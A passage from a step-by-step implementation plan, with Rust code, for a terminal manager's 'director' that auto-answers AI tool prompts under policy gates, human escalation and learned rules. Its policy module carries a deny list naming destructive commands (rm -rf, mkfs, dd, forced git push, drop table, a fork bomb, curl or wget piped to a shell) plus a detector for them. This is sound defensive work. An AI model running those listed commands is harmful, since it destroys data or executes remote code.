            engine.evaluate(&snap, Some("/srv/app"), Some(&unk_risk), snap.prompt_hash, true, &[rule.clone()], &cfg),
            PolicyDecision::Escalate { reason: AutoBlockReason::DisallowedRiskClass, .. }
        ));

        let low_conf = safe_advice(AdviceAction::SendChoice("1".to_string()), "1", 0.70);
        assert!(matches!(
            engine.evaluate(&snap, Some("/srv/app"), Some(&low_conf), snap.prompt_hash, true, &[rule.clone()], &cfg),
            PolicyDecision::Escalate { reason: AutoBlockReason::LowConfidence, .. }
        ));

        let ok = safe_advice(AdviceAction::SendChoice("1".to_string()), "1", 0.95);
        assert!(matches!(
            engine.evaluate(&snap, Some("/srv/app"), Some(&ok), snap.prompt_hash, true, &[rule], &cfg),
            PolicyDecision::Allow { ref action, ref rule_id, confidence_bps: 9500, .. }
                if action == "choice:1" && rule_id == "rule-1"
        ));
    }
}
```

- [ ] **Step 2: Run test to verify it fails**

Run: `cargo test -q --lib wm::director::policy::tests`
Expected: FAIL (`module policy not found`).

- [ ] **Step 3: Implement `src/wm/director/policy.rs`**

```rust
//! Policy-gated auto-orchestrator with hard un-overridable safety gates (`Spec 4 §3`).

use super::learning_types::{
    AutoBlockReason, LearnedRule, PolicyDecision, blocker_kind_label, compute_prompt_signature,
    cwd_matches_prefix,
};
use super::{AdviceAction, AdviceProposal, BlockerKind, BlockerSnapshot, RiskClass};
use crate::config::director::{AllowlistRule, AutoApproveMode, DirectorConfig, RuleDecision};

/// Case-insensitive destructive substrings that unconditionally block auto-unblocking.
pub const DESTRUCTIVE_PATTERNS: &[&str] = &[
    "rm -rf",
    "rm -fr",
    "sudo",
    "mkfs",
    "dd if=",
    "git push --force",
    "git push -f",
    "git reset --hard",
    "drop table",
    "drop database",
    "truncate table",
    "chmod 777",
    "chmod -r 777",
    "chown -r",
    ":(){",
    "> /dev/",
    "curl | sh",
    "wget | sh",
];

/// Linear ASCII case-insensitive substring and curl/wget pipe-to-shell scan (no regex backtracking).
pub fn match_destructive_pattern(text: &str) -> Option<&'static str> {
    let hay = text.as_bytes();
    for &pat in DESTRUCTIVE_PATTERNS {
        let needle = pat.as_bytes();
        if hay.len() >= needle.len()
            && hay.windows(needle.len()).any(|w| w.eq_ignore_ascii_case(needle))
        {
            return Some(pat);
        }
    }
    for line in text.lines() {
        let mut saw_fetcher = false;
        let mut saw_pipe = false;
        for word in line.split_ascii_whitespace() {
            if word.eq_ignore_ascii_case("curl") || word.eq_ignore_ascii_case("wget") {
                saw_fetcher = true;
            } else if saw_fetcher && word.contains('|') {
                saw_pipe = true;
                if let Some((_, rhs)) = word.split_once('|')
                    && matches!(rhs.to_ascii_lowercase().as_str(), "sh" | "bash" | "zsh")
                {
                    return Some("fetch|sh");
                }
            } else if saw_pipe
                && matches!(word.to_ascii_lowercase().as_str(), "sh" | "bash" | "zsh")
            {
                return Some("fetch|sh");
            }
        }
    }
    None
}

fn advice_action_string(advice: &AdviceProposal) -> String {
    match &advice.action {
        AdviceAction::SendChoice(key) => format!("choice:{key}"),
        AdviceAction::SendText(text) => format!("text:{text}"),
        AdviceAction::Interrupt => "interrupt".to_string(),
        AdviceAction::EscalateHuman => "escalate".to_string(),
    }
}

fn confidence_to_bps(conf: f32) -> u16 {
    if !conf.is_finite() {
        return 0;
    }
    (conf.clamp(0.0, 1.0) * 10_000.0).round() as u16
}

/// Evaluates whether a blocked pane may be auto-unblocked under `[director]` policy.
#[derive(Clone, Debug, Default)]
pub struct AutoPolicyEngine {
    paused: bool,
    auto_count: u64,
}

impl AutoPolicyEngine {
    pub fn new(paused: bool) -> Self {
        Self { paused, auto_count: 0 }
    }

    pub fn is_paused(&self) -> bool {
        self.paused
    }

    pub fn set_paused(&mut self, paused: bool) {
        self.paused = paused;
    }

    pub fn auto_count(&self) -> u64 {
        self.auto_count
    }

    pub fn record_auto_executed(&mut self) {
        self.auto_count = self.auto_count.saturating_add(1);
    }

    /// Evaluates hard safety gates first, then mode-specific allowlist / learned-rule rules.
    pub fn evaluate(
        &self,
        snapshot: &BlockerSnapshot,
        cwd: Option<&str>,
        advice: Option<&AdviceProposal>,
        expected_prompt_hash: u64,
        host_ptys: bool,
        approved_rules: &[LearnedRule],
        cfg: &DirectorConfig,
    ) -> PolicyDecision {
        // Hard un-overridable safety gates (apply in every mode except Disabled/Paused order).
        if cfg.auto_approve == AutoApproveMode::Off {
            return PolicyDecision::Escalate {
                reason: AutoBlockReason::Disabled,
                detail: "auto_approve is 'off'".to_string(),
            };
        }
        if self.paused || cfg.auto_paused {
            return PolicyDecision::Escalate {
                reason: AutoBlockReason::Paused,
                detail: "auto-orchestration is globally paused".to_string(),
            };
        }
        if !host_ptys {
            return PolicyDecision::Escalate {
                reason: AutoBlockReason::NoHostPtys,
                detail: "daemon has host_ptys = false".to_string(),
            };
        }
        if snapshot.password_locked {
            return PolicyDecision::Escalate {
                reason: AutoBlockReason::PasswordLocked,
                detail: "pane is !ECHO password locked".to_string(),
            };
        }
        if snapshot.read_only {
            return PolicyDecision::Escalate {
                reason: AutoBlockReason::ReadOnly,
                detail: "pane is PROT read-only".to_string(),
            };
        }
        if matches!(snapshot.blocker_kind, BlockerKind::SudoPassword) {
            return PolicyDecision::Escalate {
                reason: AutoBlockReason::SudoPassword,
                detail: "sudo password prompt requires human entry".to_string(),
            };
        }
        let Some(tool_id) = snapshot.tool_id.as_deref().filter(|s| !s.is_empty()) else {
            return PolicyDecision::Escalate {
                reason: AutoBlockReason::UnknownTool,
                detail: "unregistered/unknown tool cannot be auto-unblocked".to_string(),
            };
        };
        if snapshot.prompt_hash != expected_prompt_hash {
            return PolicyDecision::Escalate {
                reason: AutoBlockReason::PromptHashMismatch,
                detail: "prompt changed mid-evaluation".to_string(),
            };
        }
        let tail_joined = snapshot.prompt_tail.join("\n");
        if let Some(hit) = match_destructive_pattern(&tail_joined) {
            return PolicyDecision::Escalate {
                reason: AutoBlockReason::DestructivePattern(hit.to_string()),
                detail: format!("prompt tail matched destructive pattern '{hit}'"),
            };
        }
        if let Some(adv) = advice
            && let Some(hit) = match_destructive_pattern(&adv.payload)
        {
            return PolicyDecision::Escalate {
                reason: AutoBlockReason::DestructivePattern(hit.to_string()),
                detail: format!("proposed payload matched destructive pattern '{hit}'"),
            };
        }

        let kind_label = blocker_kind_label(&snapshot.blocker_kind);
        // 1. Explicit allowlist match (valid in Allowlist and RuleMatch modes).
        if let Some(al) = match_allowlist(&cfg.allowlist, tool_id, &kind_label, &tail_joined, cwd) {
            let action = snapshot
                .parsed_choices
                .first()
                .map(|c| format!("choice:{}", c.key))
                .unwrap_or_else(|| "choice:1".to_string());
            return PolicyDecision::Allow {
                action,
                rule_id: al.id.clone(),
                confidence_bps: 10_000,
                reason: format!("matched allowlist '{}'", al.id),
            };
        }

        if cfg.auto_approve == AutoApproveMode::Allowlist {
            return PolicyDecision::Escalate {
                reason: AutoBlockReason::NoMatchingRule,
                detail: "no [director.allowlist] rule matched".to_string(),
            };
        }

        // 2. RuleMatch mode: require operator-approved LearnedRule + safe Spec 3 AdviceProposal agreement.
        let Some(adv) = advice else {
            return PolicyDecision::Escalate {
                reason: AutoBlockReason::NoMatchingRule,
                detail: "rule_match requires an AdviceProposal".to_string(),
            };
        };
        if matches!(adv.risk_class, RiskClass::Destructive | RiskClass::Unknown) {
            return PolicyDecision::Escalate {
                reason: AutoBlockReason::DisallowedRiskClass,
                detail: format!("advice risk_class {:?} is blocked from auto-unblock", adv.risk_class),
            };
        }
        let adv_bps = confidence_to_bps(adv.confidence);
        if adv_bps < cfg.auto_min_confidence_bps {
            return PolicyDecision::Escalate {
                reason: AutoBlockReason::LowConfidence,
                detail: format!(
                    "advice confidence {adv_bps} bps < threshold {} bps",
                    cfg.auto_min_confidence_bps
                ),
            };
        }
        let sig = compute_prompt_signature(&snapshot.prompt_tail);
        let adv_action = advice_action_string(adv);
        let Some(rule) = approved_rules.iter().find(|r| {
            r.approved
                && !r.rejected
                && r.tool_id == tool_id
                && r.blocker_kind == kind_label
                && r.prompt_signature == sig
                && cwd_matches_prefix(cwd, r.cwd_prefix.as_deref())
        }) else {
            return PolicyDecision::Escalate {
                reason: AutoBlockReason::NoMatchingRule,
                detail: "no approved LearnedRule matched prompt signature".to_string(),
            };
        };
        match rule.decision {
            Some(RuleDecision::Allow) if rule.action == adv_action => PolicyDecision::Allow {
                action: adv_action,
                rule_id: rule.id.clone(),
                confidence_bps: adv_bps,
                reason: format!("approved rule '{}' agreed with advice", rule.id),
            },
            Some(RuleDecision::Deny) => PolicyDecision::Escalate {
                reason: AutoBlockReason::RuleDenied,
                detail: format!("rule '{}' is pinned to deny", rule.id),
            },
            _ => PolicyDecision::Escalate {
                reason: AutoBlockReason::NoMatchingRule,
                detail: "approved rule decision/action did not match advice".to_string(),
            },
        }
    }
}

fn match_allowlist<'a>(
    rules: &'a [AllowlistRule],
    tool_id: &str,
    kind_label: &str,
    tail_joined: &str,
    cwd: Option<&str>,
) -> Option<&'a AllowlistRule> {
    rules.iter().find(|r| {
        !r.command_prefix.trim().is_empty()
            && r.tool == tool_id
            && r.blocker_kind == kind_label
            && cwd_matches_prefix(cwd, r.cwd_prefix.as_deref())
            && tail_joined
                .lines()
                .any(|l| l.trim_start().starts_with(r.command_prefix.trim()))
    })
}
```

- [ ] **Step 4: Run tests to verify Task 3 passes**

Run: `cargo test -q --lib wm::director::policy::tests`
Expected: PASS.

- [ ] **Step 5: Commit**

```bash
git add src/wm/director/policy.rs
git commit -m "feat(director): add AutoPolicyEngine with 6 hard un-overridable safety gates"
```

---

### Task 4: Wire Learning & Policy Engine into `DirectorState`, `AdviceBundle`, and `config_write_denied` *(Wave 2)*

**Files:**
- Create: `src/wm/director/learning_ops.rs`
- Modify: `src/wm/director/mod.rs` (declare `pub mod learning_types; pub mod learner; pub mod policy; mod learning_ops;`, re-export `AutoBlockReason`, `DecisionEvent`, `LearnedRule`, `PolicyDecision`, `Precedent`, add private `journal: Option<DecisionJournal>`, `memory: RuleMemory`, `policy: AutoPolicyEngine` fields on `DirectorState`, add new `DirectorOp` variants)
- Modify: `src/wm/director/advisor.rs` (populate `AdviceBundle.precedents` from `DirectorState::precedent_strings_for`)
- Modify: `src/wm/wm_accessors.rs:88-100` (deny API-originated `DirectorOp::RuleApprove`, `DirectorOp::RuleReject`, `DirectorOp::AutoResume`; allow `DirectorOp::AutoPause`)

**Interfaces:**
- Consumes: Task 1, Task 2 (`DecisionJournal`, `RuleMemory`), Task 3 (`AutoPolicyEngine`)
- Produces:
  - New `DirectorOp` variants:
    - `PolicyShow`
    - `AutoPause`
    - `AutoResume`
    - `History { auto_only: bool, limit: usize }`
    - `RulesList`
    - `RulesCandidates`
    - `RuleApprove { rule_id: String, decision: RuleDecision }`
    - `RuleReject { rule_id: String }`
    - `AutoEvaluate`
  - `DirectorState::attach_journal(&mut self, state_dir: &Path, cfg: &DirectorConfig) -> std::io::Result<()>`
  - `DirectorState::record_decision(&mut self, snapshot: &BlockerSnapshot, cwd: Option<&str>, final_action: &str, accepted_advice: Option<bool>, source: &str, ts_ms: u64)`
  - `DirectorState::precedent_strings_for(&self, snapshot: &BlockerSnapshot, cwd: Option<&str>) -> Vec<String>`
  - `DirectorState::evaluate_auto_unblock(&mut self, target: &PaneTargetKey, cwd: Option<&str>, expected_prompt_hash: u64, host_ptys: bool, cfg: &DirectorConfig) -> (PolicyDecision, Option<AutomationEvent>)`
  - `DirectorState::policy_summary_json(&self, cfg: &DirectorConfig) -> JsonValue`
  - `DirectorState::history_json(&self, auto_only: bool, limit: usize) -> JsonValue`
  - `DirectorState::rules_json(&self, candidates_only: bool) -> JsonValue`
  - `DirectorState::auto_count(&self) -> u64` / `DirectorState::is_auto_paused(&self) -> bool`

- [ ] **Step 1: Write failing unit tests in `src/wm/director/learning_ops.rs`**

```rust
#[cfg(test)]
mod tests {
    use super::*;
    use crate::config::director::{AllowlistRule, AutoApproveMode, DirectorConfig};
    use crate::wm::director::{BlockerKind, BlockerSnapshot, DirectorState};

    fn make_snap(tool: &str, kind: BlockerKind, line: &str) -> BlockerSnapshot {
        let prompt_tail = vec![line.to_string()];
        let prompt_hash = crate::wm::director::learning_types::fnv1a_64(line.as_bytes());
        BlockerSnapshot {
            origin: "local".to_string(),
            session: "dev".to_string(),
            pane_id: 1,
            pane_key: "local:dev:1".to_string(),
            coords: "D:(1,1,1,1)".to_string(),
            tool_id: Some(tool.to_string()),
            binding_kind: "pinned".to_string(),
            state: "blocked".to_string(),
            blocker_kind: kind,
            password_locked: false,
            read_only: false,
            prompt_tail,
            prompt_hash,
            parsed_choices: Vec::new(),
            blocked_since_ms: 1000,
            snoozed_until_ms: None,
            advice: Vec::new(),
        }
    }

    #[test]
    fn evaluate_auto_unblock_emits_event_increments_counter_and_logs_auto_source() {
        let tmp = tempfile::tempdir().unwrap();
        let cfg = DirectorConfig {
            auto_approve: AutoApproveMode::Allowlist,
            allowlist: vec![AllowlistRule {
                id: "al-1".to_string(),
                tool: "grok-build".to_string(),
                blocker_kind: "YesNo".to_string(),
                command_prefix: "cargo test".to_string(),
                cwd_prefix: None,
            }],
            ..DirectorConfig::default()
        };
        let mut state = DirectorState::default();
        state.attach_journal(tmp.path(), &cfg).unwrap();

        let snap = make_snap("grok-build", BlockerKind::YesNo, "cargo test [y/N]");
        let key = ("local".to_string(), "dev".to_string(), snap.pane_id);
        let hash = snap.prompt_hash;
        state.insert_snapshot(key.clone(), snap);

        let (decision, ev) = state.evaluate_auto_unblock(&key, None, hash, true, &cfg);
        assert!(matches!(decision, PolicyDecision::Allow { .. }));
        assert!(matches!(ev, Some(AutomationEvent::DirectorAutoUnblocked { .. })));
        assert_eq!(state.auto_count(), 1);

        let auto_hist = state.recent_history(true, 10);
        assert_eq!(auto_hist.len(), 1);
        assert_eq!(auto_hist[0].source, "director:auto");
    }

    #[test]
    fn advisor_bundle_receives_precedents_from_rule_memory() {
        let mut state = DirectorState::default();
        let snap = make_snap("grok-build", BlockerKind::YesNo, "Allow cargo test?");
        for _ in 0..3 {
            state.record_decision(&snap, Some("/srv/app"), "choice:1", Some(true), "human:console", 100);
        }
        let prec = state.precedent_strings_for(&snap, Some("/srv/app"));
        assert!(!prec.is_empty());
        assert!(prec[0].contains("3/3"));
    }
}
```

- [ ] **Step 2: Run test to verify it fails**

Run: `cargo test -q --lib wm::director::learning_ops::tests`
Expected: FAIL (`module learning_ops not found`).

- [ ] **Step 3: Implement `src/wm/director/learning_ops.rs` and wire into `mod.rs`, `advisor.rs`, and `wm_accessors.rs`**

`src/wm/director/learning_ops.rs`:

```rust
//! `DirectorState` methods uniting `DecisionJournal`, `RuleMemory`, and `AutoPolicyEngine` (Spec 4).

use std::path::Path;
use std::time::{SystemTime, UNIX_EPOCH};

use super::learner::{DecisionJournal, RuleMemory};
use super::learning_types::{
    AutoBlockReason, DecisionEvent, LearnedRule, PolicyDecision, blocker_kind_label,
    compute_prompt_signature,
};
use super::policy::AutoPolicyEngine;
use super::{BlockerSnapshot, DirectorState, PaneTargetKey};
use crate::api::json::JsonValue;
use crate::api::playbook::AutomationEvent;
use crate::config::director::{DirectorConfig, RuleDecision};

fn now_ms() -> u64 {
    SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .map(|d| d.as_millis() as u64)
        .unwrap_or(0)
}

fn confidence_bps_of(decision: &PolicyDecision) -> u16 {
    match decision {
        PolicyDecision::Allow { confidence_bps, .. } => *confidence_bps,
        PolicyDecision::Escalate { .. } => 0,
    }
}

impl DirectorState {
    /// Attaches `<state_dir>/director/decisions.jsonl` (`0700`/`0600`) and replays history into `RuleMemory`.
    pub fn attach_journal(&mut self, state_dir: &Path, cfg: &DirectorConfig) -> std::io::Result<()> {
        let journal = DecisionJournal::open(state_dir)?;
        let recent = journal.load_recent(false, super::learner::MAX_MEMORY_EVENTS)?;
        self.memory = RuleMemory::from_events(&recent, cfg.rule_promote_min_hits, &cfg.rules);
        self.policy = AutoPolicyEngine::new(cfg.auto_paused);
        self.journal = Some(journal);
        Ok(())
    }

    pub fn auto_count(&self) -> u64 {
        self.policy.auto_count()
    }

    pub fn is_auto_paused(&self) -> bool {
        self.policy.is_paused()
    }

    pub fn set_auto_paused(&mut self, paused: bool) {
        self.policy.set_paused(paused);
    }

    /// Records a human or auto decision into `RuleMemory` and (if attached) `decisions.jsonl`.
    pub fn record_decision(
        &mut self,
        snapshot: &BlockerSnapshot,
        cwd: Option<&str>,
        final_action: &str,
        accepted_advice: Option<bool>,
        source: &str,
        ts_ms: u64,
    ) {
        let event = DecisionEvent {
            ts_ms,
            origin: snapshot.origin.clone(),
            session: snapshot.session.clone(),
            tool_id: snapshot.tool_id.clone(),
            blocker_kind: blocker_kind_label(&snapshot.blocker_kind),
            prompt_signature: compute_prompt_signature(&snapshot.prompt_tail),
            cwd: cwd.map(str::to_string),
            proposed_action: snapshot.advice.first().map(|a| format!("{:?}:{}", a.action, a.payload)),
            final_action: final_action.to_string(),
            accepted_advice,
            source: source.to_string(),
        };
        let sanitized = match self.journal.as_mut() {
            Some(j) => match j.append(&event, snapshot.password_locked) {
                Ok(s) => s,
                Err(e) => {
                    tracing::warn!(error = %e, "failed to append director decision journal");
                    event
                }
            },
            None => event,
        };
        self.memory.ingest(&sanitized);
    }

    /// Returns up to 5 formatted precedents for Spec 3's `AdviceBundle.precedents`.
    pub fn precedent_strings_for(&self, snapshot: &BlockerSnapshot, cwd: Option<&str>) -> Vec<String> {
        self.memory.precedent_strings_for(snapshot, cwd)
    }

    /// Evaluates auto-unblock policy for `target`. On `Allow`, increments `auto_count`, appends
    /// `source = "director:auto"` to `decisions.jsonl`, and returns `AutomationEvent::DirectorAutoUnblocked`.
    pub fn evaluate_auto_unblock(
        &mut self,
        target: &PaneTargetKey,
        cwd: Option<&str>,
        expected_prompt_hash: u64,
        host_ptys: bool,
        cfg: &DirectorConfig,
    ) -> (PolicyDecision, Option<AutomationEvent>) {
        let Some(snapshot) = self.snapshot(target).cloned() else {
            return (
                PolicyDecision::Escalate {
                    reason: AutoBlockReason::PromptHashMismatch,
                    detail: "target snapshot no longer present".to_string(),
                },
                None,
            );
        };
        let advice = snapshot.advice.first();
        let approved = self.memory.approved_rules();
        let decision = self.policy.evaluate(
            &snapshot,
            cwd,
            advice,
            expected_prompt_hash,
            host_ptys,
            &approved,
            cfg,
        );
        match &decision {
            PolicyDecision::Allow { action, rule_id, reason, .. } => {
                self.policy.record_auto_executed();
                self.record_decision(&snapshot, cwd, action, Some(true), "director:auto", now_ms());
                let event = AutomationEvent::DirectorAutoUnblocked {
                    origin: snapshot.origin.clone(),
                    session: snapshot.session.clone(),
                    pane_id: snapshot.pane_id,
                    tool_id: snapshot.tool_id.clone().unwrap_or_default(),
                    blocker_kind: blocker_kind_label(&snapshot.blocker_kind),
                    action: action.clone(),
                    rule_id: rule_id.clone(),
                    confidence_bps: confidence_bps_of(&decision),
                    reason: reason.clone(),
                };
                (decision, Some(event))
            }
            PolicyDecision::Escalate { .. } => (decision, None),
        }
    }

    pub fn recent_history(&self, auto_only: bool, limit: usize) -> Vec<DecisionEvent> {
        self.journal
            .as_ref()
            .and_then(|j| j.load_recent(auto_only, limit).ok())
            .unwrap_or_default()
    }

    pub fn candidate_rules(&self) -> Vec<LearnedRule> {
        self.memory.candidates()
    }

    pub fn all_rules(&self) -> Vec<LearnedRule> {
        self.memory.all_rules()
    }

    pub fn approve_rule(&mut self, rule_id: &str, decision: RuleDecision) -> Result<LearnedRule, String> {
        self.memory.approve_rule(rule_id, decision)
    }

    pub fn reject_rule(&mut self, rule_id: &str) -> Result<LearnedRule, String> {
        self.memory.reject_rule(rule_id)
    }

    pub fn policy_summary_json(&self, cfg: &DirectorConfig) -> JsonValue {
        JsonValue::obj([
            ("auto_approve", JsonValue::String(cfg.auto_approve.as_str().to_string())),
            ("auto_paused", JsonValue::Bool(self.policy.is_paused() || cfg.auto_paused)),
            ("auto_count", JsonValue::Number(self.policy.auto_count() as i64)),
            ("auto_min_confidence_bps", JsonValue::Number(i64::from(cfg.auto_min_confidence_bps))),
            ("rule_promote_min_hits", JsonValue::Number(cfg.rule_promote_min_hits as i64)),
            ("allowlist_count", JsonValue::Number(cfg.allowlist.len() as i64)),
            ("candidate_rules", JsonValue::Number(self.memory.candidates().len() as i64)),
            ("approved_rules", JsonValue::Number(self.memory.approved_rules().len() as i64)),
        ])
    }

    pub fn history_json(&self, auto_only: bool, limit: usize) -> JsonValue {
        let items: Vec<JsonValue> = self
            .recent_history(auto_only, limit)
            .into_iter()
            .map(|e| {
                JsonValue::obj([
                    ("ts_ms", JsonValue::Number(e.ts_ms as i64)),
                    ("origin", JsonValue::String(e.origin)),
                    ("session", JsonValue::String(e.session)),
                    ("tool_id", e.tool_id.map_or(JsonValue::Null, JsonValue::String)),
                    ("blocker_kind", JsonValue::String(e.blocker_kind)),
                    ("prompt_signature", JsonValue::String(e.prompt_signature)),
                    ("final_action", JsonValue::String(e.final_action)),
                    ("accepted_advice", e.accepted_advice.map_or(JsonValue::Null, JsonValue::Bool)),
                    ("source", JsonValue::String(e.source)),
                ])
            })
            .collect();
        JsonValue::obj([
            ("auto_only", JsonValue::Bool(auto_only)),
            ("events", JsonValue::Array(items)),
        ])
    }

    pub fn rules_json(&self, candidates_only: bool) -> JsonValue {
        let list = if candidates_only {
            self.memory.candidates()
        } else {
            self.memory.all_rules()
        };
        let items: Vec<JsonValue> = list
            .into_iter()
            .map(|r| {
                JsonValue::obj([
                    ("id", JsonValue::String(r.id)),
                    ("tool_id", JsonValue::String(r.tool_id)),
                    ("blocker_kind", JsonValue::String(r.blocker_kind)),
                    ("prompt_signature", JsonValue::String(r.prompt_signature)),
                    ("summary", JsonValue::String(r.summary)),
                    ("action", JsonValue::String(r.action)),
                    ("hits", JsonValue::Number(r.hits as i64)),
                    ("denials", JsonValue::Number(r.denials as i64)),
                    ("approved", JsonValue::Bool(r.approved)),
                    ("decision", r.decision.map_or(JsonValue::Null, |d| JsonValue::String(d.as_str().to_string()))),
                ])
            })
            .collect();
        JsonValue::obj([("rules", JsonValue::Array(items))])
    }
}
```

In `src/wm/director/advisor.rs`, update `build_advice_bundle(snapshot: &BlockerSnapshot, recent_context: RecentContext, precedents: Vec<String>) -> Option<AdviceBundle>` to set `precedents` instead of hardcoding `Vec::new()` (returning `None` when `snapshot.password_locked`).

In `src/wm/wm_accessors.rs::config_write_denied`, add before the `writes` check:
```rust
        if let Action::Director(op) = action {
            use crate::wm::director::DirectorOp;
            if matches!(
                op,
                DirectorOp::AutoResume | DirectorOp::RuleApprove { .. } | DirectorOp::RuleReject { .. }
            ) {
                return Some(
                    "director policy resume and rule approval/rejection cannot be changed over the API"
                        .to_string(),
                );
            }
        }
```

- [ ] **Step 4: Run tests to verify Task 4 passes**

Run: `cargo test -q --lib wm::director::`
Expected: PASS.

- [ ] **Step 5: Commit**

```bash
git add src/wm/director/learning_ops.rs src/wm/director/mod.rs src/wm/director/advisor.rs src/wm/wm_accessors.rs
git commit -m "feat(director): wire DecisionJournal, RuleMemory precedents, and AutoPolicyEngine into DirectorState"
```

---

### Task 5: Console Rules/History Views & `Auto: N` Counter Badge *(Wave 3 — parallel with Tasks 6 & 7)*

**Files:**
- Create: `src/ui/director_views.rs`
- Modify: `src/ui/director_console.rs` (add `ConsoleTab::{Queue, Rules, History}`, `history_auto_only: bool`, handle keys `R`/`H`/`Q`/`a`/`p`/`x`/`P`/`Ctrl+C`, render header badge `Auto: N` / `AUTO:PAUSED` / `AUTO:<mode>`)
- Modify: `src/ui/oia.rs:50-80` (optional `Auto: N` / `AUTO:PAUSED` suffix ONLY on `render_oia_status_bar_with_surface` when `auto_count > 0 || auto_paused`; leave `render_oia_status_bar{,_themed}` byte-identical)

**Interfaces:**
- Consumes: Task 4 (`DirectorState::{recent_history, candidate_rules, all_rules, auto_count, is_auto_paused}`, `DirectorOp::{AutoPause, AutoResume, RuleApprove, RuleReject}`)
- Produces:
  - `pub enum DirectorTab { Queue, Rules, History }`
  - `pub fn render_rules_tab(wm: &WindowManager, area: Rect, palette: &ThemePalette, buf: &mut Buffer)`
  - `pub fn render_history_tab(wm: &WindowManager, area: Rect, auto_only: bool, palette: &ThemePalette, buf: &mut Buffer)`
  - `pub fn auto_status_badge(mode: AutoApproveMode, paused: bool, auto_count: u64) -> String`

- [ ] **Step 1: Write failing `TestBackend` snapshot/assertion tests in `src/ui/director_views.rs`**

```rust
#[cfg(test)]
mod tests {
    use super::*;
    use crate::config::director::AutoApproveMode;

    #[test]
    fn auto_badge_reflects_mode_pause_and_count() {
        assert_eq!(auto_status_badge(AutoApproveMode::Off, false, 0), "Auto: OFF");
        assert_eq!(auto_status_badge(AutoApproveMode::Allowlist, false, 3), "Auto: 3 [allowlist]");
        assert_eq!(auto_status_badge(AutoApproveMode::RuleMatch, true, 7), "AUTO:PAUSED (7)");
    }

    #[test]
    fn rules_and_history_views_render_empty_states_cleanly() {
        let wm = WindowManager::new_headless(24, 80);
        let area = Rect::new(0, 0, 76, 14);
        let mut buf = Buffer::empty(area);
        render_rules_tab(&wm, area, &ThemePalette::default(), &mut buf);
        let rules_text: String = (0..area.height)
            .map(|y| (0..area.width).map(|x| buf[(x, y)].symbol()).collect::<String>())
            .collect::<Vec<_>>()
            .join("\n");
        assert!(rules_text.contains("RULES"), "{rules_text}");

        let mut buf2 = Buffer::empty(area);
        render_history_tab(&wm, area, true, &ThemePalette::default(), &mut buf2);
        let hist_text: String = (0..area.height)
            .map(|y| (0..area.width).map(|x| buf2[(x, y)].symbol()).collect::<String>())
            .collect::<Vec<_>>()
            .join("\n");
        assert!(hist_text.contains("AUTO ONLY"), "{hist_text}");
    }
}
```

- [ ] **Step 2: Run test to verify it fails**

Run: `cargo test -q --lib ui::director_views::tests`
Expected: FAIL (`module director_views not found`).

- [ ] **Step 3: Implement `src/ui/director_views.rs` and hook into `director_console.rs` and `oia.rs`**

```rust
//! `Rules` and `History` tabs for the Central Unblock Console (`Spec 4 §1, §3.2`).

use ratatui::buffer::Buffer;
use ratatui::layout::Rect;
use ratatui::style::{Modifier, Style};
use ratatui::text::{Line, Span};
use ratatui::widgets::{Paragraph, Widget};

use crate::config::director::AutoApproveMode;
use crate::ui::theme::ThemePalette;
use crate::wm::WindowManager;

/// Active tab inside `Modal::DirectorConsole`.
#[derive(Clone, Copy, Debug, Default, PartialEq, Eq)]
pub enum DirectorTab {
    #[default]
    Queue,
    Rules,
    History,
}

/// Header counter badge shown in `DirectorConsole` and opt-in OIA suffix.
pub fn auto_status_badge(mode: AutoApproveMode, paused: bool, auto_count: u64) -> String {
    if paused {
        return format!("AUTO:PAUSED ({auto_count})");
    }
    match mode {
        AutoApproveMode::Off => "Auto: OFF".to_string(),
        m => format!("Auto: {auto_count} [{}]", m.as_str()),
    }
}

/// Renders candidate and operator-approved `LearnedRule` entries.
pub fn render_rules_tab(wm: &WindowManager, area: Rect, palette: &ThemePalette, buf: &mut Buffer) {
    let mut lines = vec![Line::from(Span::styled(
        " RULES  [p=Approve allow  x=Reject  Q=Queue  H=History  P=Pause/Resume]",
        Style::default().fg(palette.prompt_prefix_fg).add_modifier(Modifier::BOLD),
    ))];
    let rules = wm.director().all_rules();
    if rules.is_empty() {
        lines.push(Line::from("  No candidate or approved rules yet."));
    } else {
        for r in rules.iter().take(area.height.saturating_sub(2) as usize) {
            let tag = if r.approved { "[PIN]" } else { "[CAND]" };
            lines.push(Line::from(format!(
                "  {tag} {} {} ({} hits, {} deny) -> {}  {}",
                r.id, r.tool_id, r.hits, r.denials, r.action, r.summary
            )));
        }
    }
    Paragraph::new(lines).render(area, buf);
}

/// Renders recent `decisions.jsonl` entries with optional `--auto` filter.
pub fn render_history_tab(
    wm: &WindowManager,
    area: Rect,
    auto_only: bool,
    palette: &ThemePalette,
    buf: &mut Buffer,
) {
    let mode_lbl = if auto_only { "AUTO ONLY" } else { "ALL" };
    let mut lines = vec![Line::from(Span::styled(
        format!(" HISTORY [{mode_lbl}]  [a=Toggle auto filter  Q=Queue  R=Rules  P=Pause/Resume]"),
        Style::default().fg(palette.prompt_prefix_fg).add_modifier(Modifier::BOLD),
    ))];
    let limit = area.height.saturating_sub(2).max(1) as usize;
    let events = wm.director().recent_history(auto_only, limit);
    if events.is_empty() {
        lines.push(Line::from("  No recorded decisions."));
    } else {
        for ev in events.iter().rev() {
            lines.push(Line::from(format!(
                "  [{}] {} {} {} -> {}",
                ev.source,
                ev.tool_id.as_deref().unwrap_or("unknown"),
                ev.session,
                ev.blocker_kind,
                ev.final_action
            )));
        }
    }
    Paragraph::new(lines).render(area, buf);
}
```

In `src/ui/director_console.rs`:
- Add `Q` -> `DirectorTab::Queue`, `R` -> `DirectorTab::Rules`, `H` -> `DirectorTab::History`, `a` (when on `History`) -> toggle `history_auto_only`, `p` (when on `Rules`) -> `Action::Director(DirectorOp::RuleApprove { rule_id, decision: RuleDecision::Allow })`, `x` (when on `Rules`) -> `Action::Director(DirectorOp::RuleReject { rule_id })`, `P` or `Ctrl+C` -> toggle `Action::Director(DirectorOp::AutoPause)` / `AutoResume`.
- Render `auto_status_badge(cfg.director.auto_approve, wm.director().is_auto_paused(), wm.director().auto_count())` in the Console title bar.

In `src/ui/oia.rs`:
- Inside `render_oia_status_bar_with_surface`, leave `render_oia_status_bar` and `render_oia_status_bar_themed` untouched; add a helper `pub fn oia_auto_badge(paused: bool, auto_count: u64) -> Option<String>` returning `Some(format!("AUTO:PAUSED ({auto_count})"))` if `paused`, `Some(format!("Auto: {auto_count}"))` if `auto_count > 0`, else `None`.

- [ ] **Step 4: Run tests to verify Task 5 passes**

Run: `cargo test -q --lib ui::director_views::tests ui::director_console::tests`
Expected: PASS.

- [ ] **Step 5: Commit**

```bash
